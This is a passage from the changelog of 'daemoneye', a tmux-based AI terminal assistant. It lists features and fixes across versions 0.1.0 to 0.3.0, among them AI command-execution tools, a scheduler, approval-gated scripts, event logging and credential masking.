- `BUFFER_COUNTER` provides unique tmux buffer names (`de-rb-N`) for concurrent `read_file` calls

---

## [0.3.0]

### Added
- **Multi-provider support** — Anthropic Claude, OpenAI, Google Gemini, Ollama, LM Studio
- **`watch_pane` AI tool** — blocks until a regex pattern matches pane output, the watched command exits, or a timeout fires; hook-based SIGUSR1 notification
- **`list_panes` AI tool** — enumerate all panes in the session with ID, window-relative index, window name, command, cwd, and title
- `get_terminal_context` AI tool — fresh on-demand tmux snapshot without a full AI turn
- `schedule_command`, `list_schedules`, `cancel_schedule`, `delete_schedule` AI tools
- `write_script`, `read_script`, `list_scripts`, `delete_script` AI tools; scripts stored at `~/.daemoneye/scripts/` with mode 0700
- `daemoneye status` subcommand
- `daemoneye setup` prints systemd service file and recommended tmux keybinding
- Hook-based foreground completion via `pane-title-changed` (replaces 20 ms poll)
- `DAEMON_START` global for uptime reporting
- Multi-line chat input — input box grows dynamically up to 5 rows; collapses on submit
- `user@host` shown in chat input border
- Input history navigation (↑/↓), cursor movement (←/→, Home/End, Ctrl+A/E), kill shortcuts (Ctrl+K/U)

### Fixed
- Gemini malformed tool-call recovery — robust regex handles any argument order and both quote styles
- Non-blocking flag on pane picker input cleared during `sync_read_line()`
- Pane titles escaped to prevent shell injection

### Changed
- Codebase modularised into `src/daemon/`, `src/ai/`, `src/cli/`, `src/tmux/`

---

## [0.2.0]

### Added
- **Scheduler** — `ScheduleStore` with `Once`, `Every`, and per-minute tick; jobs run in dedicated `de-sj-*` tmux windows left in place on failure
- **Watchdog** — AI-powered runbook analysis triggered by scheduled jobs; configurable notification hook (`[notifications] on_alert`)
- **Scripts directory** — `~/.daemoneye/scripts/`; script writes and deletes are approval-gated
- Background execution window prefix constants (`de-bg-*`, `de-sj-*`)
- `remain-on-exit on` for background windows — output preserved for inspection after failure
- Structured event log (`events.jsonl`) — every executed command, AI turn, and lifecycle event appended as a single JSON object
- `pane-died` global hook — notifies daemon when a background pane exits; triggers output capture and `[Background Task Completed]` history injection
- Sudo password prompt in the chat interface (echo disabled) for background commands requiring `sudo`
- `daemoneye ask <query>` single-turn subcommand
- `daemoneye logs` — streams `daemon.log` to the terminal

### Fixed
- Background window creation: use `session:` target to avoid index 0 collision
- Gemini Thought round-trip preserved across streaming

---

## [0.1.0]

Initial release.

### Added
- Background daemon with `fork(2)` / `setsid` lifecycle; PID file at `~/.daemoneye/var/run/daemoneye.pid`
- Unix domain socket IPC at `~/.daemoneye/var/run/daemoneye.sock`; newline-delimited JSON wire protocol
- `daemoneye chat` — interactive multi-turn chat session with full conversation history
- `daemoneye daemon` — start the daemon; `--console` logs to stdout; `--log-file` overrides log path
- AI streaming via server-sent events from Anthropic Claude
- `run_terminal_command` AI tool — foreground (injected into user pane via `send-keys`) and background (dedicated `de-bg-*` tmux window) execution modes
- tmux `capture-pane` context snapshot on first turn: active pane contents, non-active pane summaries, session environment
- Sensitive-data masking (`ai/filter.rs`) — AWS keys, PEM keys, GCP service accounts, JWT tokens, GitHub PATs, database URLs, credit card numbers, SSNs; user-defined patterns via config
- API key resolution from environment variables (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `GEMINI_API_KEY`)
- `~/.daemoneye/etc/config.toml` configuration with `[ai]`, `[notifications]`, `[webhook]`, and `[ghost]` sections
- `daemoneye daemon --console` for interactive troubleshooting
